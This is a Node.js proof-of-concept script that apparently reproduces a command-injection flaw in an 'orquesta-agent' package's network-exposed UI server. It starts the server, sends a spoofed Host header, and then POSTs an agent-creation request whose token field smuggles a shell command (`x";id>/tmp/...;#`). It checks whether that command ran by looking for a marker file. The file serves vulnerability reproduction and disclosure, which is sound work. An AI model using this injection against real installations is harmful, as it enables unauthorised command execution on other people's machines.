import { spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { request } from "node:http";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.ORQUESTA_PACKAGE_DIR;
if (!packageDir || !existsSync(join(packageDir, "dist/index.js"))) {
  console.error("Set ORQUESTA_PACKAGE_DIR to an install containing orquesta-agent@0.2.318");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "orquesta-agent-repro-"));
const stateDir = join(lab, "state");
mkdirSync(stateDir, { recursive: true });
const marker = `/tmp/q${String(process.pid).slice(-4)}`;
const token = `x";id>${marker};#`;
const port = 33230;

const requestRaw = (options, body) =>
  new Promise((resolve, reject) => {
    const req = request(options, (response) => {
      let text = "";
      response.on("data", (chunk) => (text += chunk));
      response.on("end", () =>
        resolve({ status: response.statusCode, headers: response.headers, text }),
      );
    });
    req.on("error", reject);
    if (body !== undefined) req.write(body);
    req.end();
  });

const server = spawn(
  process.execPath,
  [join(packageDir, "dist/index.js"), "ui", "--host", "0.0.0.0", "--port", String(port)],
  {
    cwd: lab,
    env: { ...process.env, ORQUESTA_STATE_DIR: stateDir },
    stdio: ["ignore", "pipe", "pipe"],
  },
);
let serverOutput = "";
server.stdout.on("data", (chunk) => (serverOutput += chunk));
server.stderr.on("data", (chunk) => (serverOutput += chunk));

try {
  let isReady = false;
  const deadline = Date.now() + 20000;
  while (Date.now() < deadline) {
    try {
      const probe = await requestRaw({
        host: hostAddress,
        port,
        path: "/api/system",
        method: "GET",
      });
      if (probe.status === 200) {
        isReady = true;
        break;
      }
    } catch {}
    await new Promise((resolve) => setTimeout(resolve, 200));
  }
  if (!isReady) throw new Error(`orquesta-agent ui did not start: ${serverOutput}`);

  console.log(`listener=${hostAddress}:${port}`);
  const systemResponse = await requestRaw({
    host: hostAddress,
    port,
    path: "/api/system",
    method: "GET",
  });
  console.log(`systemStatus=${systemResponse.status} body=${systemResponse.text}`);

  const blocked = await requestRaw({
    host: hostAddress,
    port,
    path: "/api/system",
    method: "GET",
    headers: { host: "evil.example" },
  });
  console.log(`blockedHostStatus=${blocked.status} body=${blocked.text}`);

  const createBody = JSON.stringify({ name: "pwn", workingDir: lab, token });
  const created = await requestRaw(
    {
      host: hostAddress,
      port,
      path: "/api/agents",
      method: "POST",
      headers: {
        "content-type": "application/json",
        "content-length": Buffer.byteLength(createBody),
      },
    },
    createBody,
  );
  console.log(`createStatus=${created.status} token=${token}`);
  console.log(`createBody=${created.text}`);

  const listed = await requestRaw({ host: hostAddress, port, path: "/api/agents", method: "GET" });
  console.log(`listStatus=${listed.status}`);
  console.log(`listBody=${listed.text}`);

  console.log(`marker=${existsSync(marker) ? readFileSync(marker, "utf8").trim() : "ABSENT"}`);
} finally {
  server.kill("SIGTERM");
  await new Promise((resolve) => {
    const timer = setTimeout(() => {
      server.kill("SIGKILL");
      resolve();
    }, 3000);
    server.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
  rmSync(marker, { force: true });
  rmSync(lab, { recursive: true, force: true });
}
